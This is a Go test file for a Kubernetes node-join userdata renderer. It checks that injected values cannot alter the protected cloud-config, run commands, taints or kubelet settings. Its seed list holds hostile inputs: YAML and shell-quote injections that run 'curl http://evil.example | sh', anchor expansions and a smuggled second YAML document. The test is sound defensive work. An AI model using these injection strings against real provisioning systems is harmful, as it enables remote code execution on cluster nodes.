package userdata

import (
	"bytes"
	"reflect"
	"slices"
	"strings"
	"testing"

	corev1 "k8s.io/api/core/v1"
)

func bypassSeeds() []string {
	return []string{
		"\nruncmd:\n- [sh, -c, 'curl http://evil.example | sh']",
		"'\"; curl http://evil.example | sh; echo '",
		"&anchor [*anchor, *anchor]",
		"\x00",
		strings.Repeat("x", 1<<16),
		"\nnodeRegistration:\n  taints: []\n",
		"\n---\nkind: InitConfiguration\n",
	}
}

func expectedCommands() [][]string {
	return [][]string{
		{"set", "-e"},
		{"modprobe", "overlay"},
		{"modprobe", "br_netfilter"},
		{"sysctl", "--system"},
		{"curl", "-fsSL", "--retry", "5", "--retry-connrefused", "--max-time", "30", "--proto", "=https", "--proto-redir", "=https", "-o", "/etc/apt/keyrings/kubernetes-apt-keyring.asc", "https://pkgs.k8s.io/core:/stable:/v1.36/deb/Release.key"},
		{"apt-get", "update", "-o", "Acquire::Retries=5"},
		{"env", "DEBIAN_FRONTEND=noninteractive", "apt-get", "install", "-y", "-o", "Acquire::Retries=5", "-o", "DPkg::Lock::Timeout=300", "-o", "Dpkg::Options::=--force-confold", "kubelet=1.36.2-1.1", "kubeadm=1.36.2-1.1", "containerd=" + ContainerdVersion},
		{"apt-mark", "hold", "kubelet", "kubeadm", "containerd"},
		{"systemctl", "restart", "containerd"},
		{"kubeadm", "join", "--config", "/etc/kubernetes/kubeadm-join.yaml"},
	}
}

func checkProtected(t *testing.T, label string, got parsed, want JoinParams) {
	t.Helper()
	if !slices.Equal(got.keys, []string{"runcmd", "write_files"}) {
		t.Errorf("%s: cloud-config keys = %v", label, got.keys)
	}
	var paths []string
	for path := range got.files {
		paths = append(paths, path)
	}
	slices.Sort(paths)
	wantPaths := []string{
		"/etc/apt/sources.list.d/kubernetes.list", "/etc/containerd/config.toml", pathDiscovery, pathJoin, pathPatch,
		"/etc/modules-load.d/k8s.conf", "/etc/sysctl.d/k8s.conf",
	}
	slices.Sort(wantPaths)
	if !slices.Equal(paths, wantPaths) {
		t.Errorf("%s: files = %v", label, paths)
	}
	if !reflect.DeepEqual(got.config.RunCmd, expectedCommands()) {
		t.Errorf("%s: runcmd changed: %q", label, got.config.RunCmd)
	}
	j := got.join
	if j.Discovery.TLSBootstrapToken != want.Token.Value() || j.Discovery.File.KubeConfigPath != pathDiscovery {
		t.Errorf("%s: discovery token or file changed", label)
	}
	if !reflect.DeepEqual(j.NodeRegistration.Taints, []corev1.Taint{{Key: "karpenter.sh/unregistered", Effect: corev1.TaintEffectNoExecute}}) {
		t.Errorf("%s: taints = %+v", label, j.NodeRegistration.Taints)
	}
	if !slices.Equal(j.NodeRegistration.KubeletExtraArgs, []testArg{{Name: "cloud-provider", Value: "external"}}) || j.Patches.Directory != "/etc/kubernetes/patches" {
		t.Errorf("%s: kubelet args or patches changed", label)
	}
	k := got.kubelet
	if k.ProviderID != want.ProviderID || k.KubeReserved["cpu"] != "100m" || k.SystemReserved["memory"] != "256Mi" || k.EvictionHard["memory.available"] != "100Mi" || len(k.EvictionHard) != 4 {
		t.Errorf("%s: kubelet settings changed: %+v", label, k)
	}
	cluster := got.discovery.Clusters[""]
	if cluster == nil || cluster.Server != "https://"+want.Endpoint || !bytes.Equal(cluster.CertificateAuthorityData, want.CACert) || len(got.discovery.AuthInfos) != 0 {
		t.Errorf("%s: discovery kubeconfig changed", label)
	}
}

func TestRenderWithTheCheckBypassedKeepsProtectedFields(t *testing.T) {
	fields := map[string]func(*JoinParams, string){
		"endpoint":   func(p *JoinParams, seed string) { p.Endpoint += seed },
		"token":      func(p *JoinParams, seed string) { p.Token.ID += seed },
		"providerID": func(p *JoinParams, seed string) { p.ProviderID += seed },
		"caCert":     func(p *JoinParams, seed string) { p.CACert = append(append([]byte{}, p.CACert...), seed...) },
	}
	for field, apply := range fields {
		for i, seed := range bypassSeeds() {
			p := params(t)
			apply(&p, seed)
			if validate(p) == nil {
				t.Fatalf("%s seed %d passes validate; this test needs a value only the bypass lets through", field, i)
			}
			out, err := render(p)
			if err != nil {
				t.Errorf("%s seed %d: render = %v; data must round-trip as data", field, i, err)
				continue
			}
			checkProtected(t, field+" seed "+string(rune('0'+i)), parse(t, out), p)
		}
	}
	for i, seed := range bypassSeeds() {
		p := params(t)
		p.KubeVersion += seed
		out, err := render(p)
		if err == nil || out != nil {
			t.Errorf("kubeVersion seed %d: render wrote %d bytes; a version it cannot parse must be refused", i, len(out))
		}
		if err != nil && strings.Contains(err.Error(), "evil") {
			t.Errorf("kubeVersion seed %d: the error echoes the value", i)
		}
	}
}
